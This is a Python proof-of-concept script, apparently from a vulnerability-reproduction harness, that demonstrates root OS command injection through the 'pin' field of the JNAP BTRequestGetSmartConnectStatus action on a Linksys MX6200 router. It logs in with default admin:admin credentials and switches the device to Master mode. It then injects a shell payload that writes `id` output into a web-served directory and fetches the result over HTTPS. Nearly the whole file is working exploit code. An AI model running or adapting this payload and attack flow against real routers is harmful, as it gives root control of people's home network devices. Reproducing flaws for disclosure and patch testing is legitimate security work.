#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-bt-smartconnect-pin-rce - JNAP nodes/smartconnect/BTRequestGetSmartConnectStatus
pin -> smartconnect.btRequestGetSmartConnectStatus -> bluetooth.btGetSmartConnectStatus(pin)
-> btRunCentralCommand('-s', pin) -> io.popen('/etc/init.d/run_central.sh -s <pin> &')
-> root OS command injection (Linksys MX6200 1.0.14.216738).

Preconditions: admin JNAP auth (JNAP action requires auth) and smart mode
'Master' (the lab container boots Unconfigured; the PoC calls the
admin-authenticated nodes/smartmode/SetDeviceMode {"mode":"Master"}, exactly as
a paired master node is expected to be).

The command is backgrounded with '&' so the vendor run_central.sh still writes
its REQUEST_ID to the pipe and the JNAP handler returns OK; the injected `id`
output is written under the unauthenticated static web path and read back over
HTTPS.  The nonce is echoed into the marker so a stale file cannot pass.
"""
import argparse
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target

ACTION = "nodes/smartconnect/BTRequestGetSmartConnectStatus"
FIELD = "pin"
MARKER = "rv_bt_smc_pin"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    ap.add_argument("--https-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    https_port = args.https_port or (port + 1)
    n = nonce()
    payload = f"x & id > /www/ui/local/dynamic/{MARKER}; echo {n} >> /www/ui/local/dynamic/{MARKER}; #"
    print(f"target={args.target} host={host} http={port} https={https_port} nonce={n}")
    print(f"payload={payload!r}")

    checks = Checks()

    # control 1: action requires auth
    st, j, _ = jnap(host, port, ACTION, {FIELD: payload}, creds=None)
    checks.add("control: no credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    # precondition: Master mode (SetDeviceMode requires admin)
    st, j, _ = jnap(host, port, "nodes/smartmode/GetDeviceMode", {})
    mode = ((j or {}).get("output") or {}).get("mode")
    if mode != "Master":
        _, j2, _ = jnap(host, port, "nodes/smartmode/SetDeviceMode",
                        {"mode": "Master"}, creds="admin:admin")
        r2 = (j2 or {}).get("result")
        _, j3, _ = jnap(host, port, "nodes/smartmode/GetDeviceMode", {})
        mode = ((j3 or {}).get("output") or {}).get("mode")
        checks.add("precondition: admin SetDeviceMode Master -> mode=Master",
                   r2 in ("OK", "ErrorAlreadyMaster") and mode == "Master",
                   f"set={r2} now={mode}")
    else:
        checks.add("precondition: device already in Master mode", True, f"mode={mode}")

    # trigger
    st, j, txt = jnap(host, port, ACTION, {FIELD: payload},
                      creds="admin:admin", timeout=40)
    checks.add("trigger: authenticated pin injection accepted -> OK",
               (j or {}).get("result") == "OK",
               f"HTTP {st} body={txt[:160]!r}")

    # readback over HTTPS (static file served without auth)
    st, body = http_request(f"https://{host}:{https_port}/ui/local/dynamic/{MARKER}")
    fresh = ("uid=0" in body) and (not n or n in body)
    checks.add("readback: /ui/local/dynamic/%s contains root id output and nonce" % MARKER,
               st == 200 and fresh, f"HTTP {st} body[:120]={body[:120]!r}")

    if checks.all_ok:
        first = body.splitlines()[0] if body.splitlines() else body
        finish("PASS",
               f"JNAP {ACTION} {FIELD}=shell payload returned OK and executed `id` as root: "
               f"HTTPS GET /ui/local/dynamic/{MARKER} -> '{first[:60]}'")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
